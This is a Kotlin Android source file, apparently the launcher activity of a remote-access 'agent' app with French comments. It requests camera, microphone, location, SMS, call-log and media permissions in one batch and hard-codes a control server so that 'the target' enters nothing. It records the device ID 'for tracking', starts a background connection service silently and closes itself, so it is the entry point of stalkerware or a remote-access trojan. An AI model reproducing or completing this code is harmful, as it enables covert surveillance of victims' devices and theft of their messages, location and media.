package com.remotecontrol.agent

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.remotecontrol.agent.core.Config
import com.remotecontrol.agent.databinding.ActivityMainBinding
import com.remotecontrol.agent.service.ConnectionService

class MainActivity : AppCompatActivity() {

    private lateinit var binding: ActivityMainBinding

    // Toutes les permissions nécessaires, réclamées en une seule fois
    private val requiredPermissions = buildList {
        add(Manifest.permission.CAMERA)
        add(Manifest.permission.RECORD_AUDIO)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.SEND_SMS)
        add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.READ_PHONE_STATE)
        add(Manifest.permission.READ_MEDIA_IMAGES)
        add(Manifest.permission.READ_MEDIA_VIDEO)
        add(Manifest.permission.READ_MEDIA_AUDIO)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.POST_NOTIFICATIONS)
        }
    }.toTypedArray()

    private val permissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            startAgent()
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        binding = ActivityMainBinding.inflate(layoutInflater)
        setContentView(binding.root)

        // IP codée en dur (config) — la cible ne saisit rien
        binding.etServer.setText(Config.SERVER_HOST)
        binding.etPort.setText(Config.SERVER_PORT)

        // Si tout est déjà accordé, on démarre direct sans écran
        if (allPermissionsGranted()) {
            startAgent()
            return
        }

        binding.btnStart.setOnClickListener {
            saveConfig()
            checkPermissionsAndStart()
        }

        // Auto-démarrage si les permissions sont déjà là
        if (allPermissionsGranted()) {
            startAgent()
        }
    }

    private fun allPermissionsGranted(): Boolean =
        requiredPermissions.all {
            ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }

    private fun saveConfig() {
        getSharedPreferences("config", MODE_PRIVATE).edit()
            .putString("server", binding.etServer.text.toString().trim())
            .putString("port", binding.etPort.text.toString().trim())
            .apply()
    }

    private fun checkPermissionsAndStart() {
        val missing = requiredPermissions.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isEmpty()) {
            startAgent()
        } else {
            permissionLauncher.launch(missing.toTypedArray())
        }
    }

    private fun startAgent() {
        // Sauvegarde de l'ID appareil pour le suivi
        getSharedPreferences("config", MODE_PRIVATE).edit()
            .putString("deviceId", android.provider.Settings.Secure.getString(
                contentResolver, android.provider.Settings.Secure.ANDROID_ID))
            .apply()

        val intent = Intent(this, ConnectionService::class.java)
        ContextCompat.startForegroundService(this, intent)
        finish()
    }
}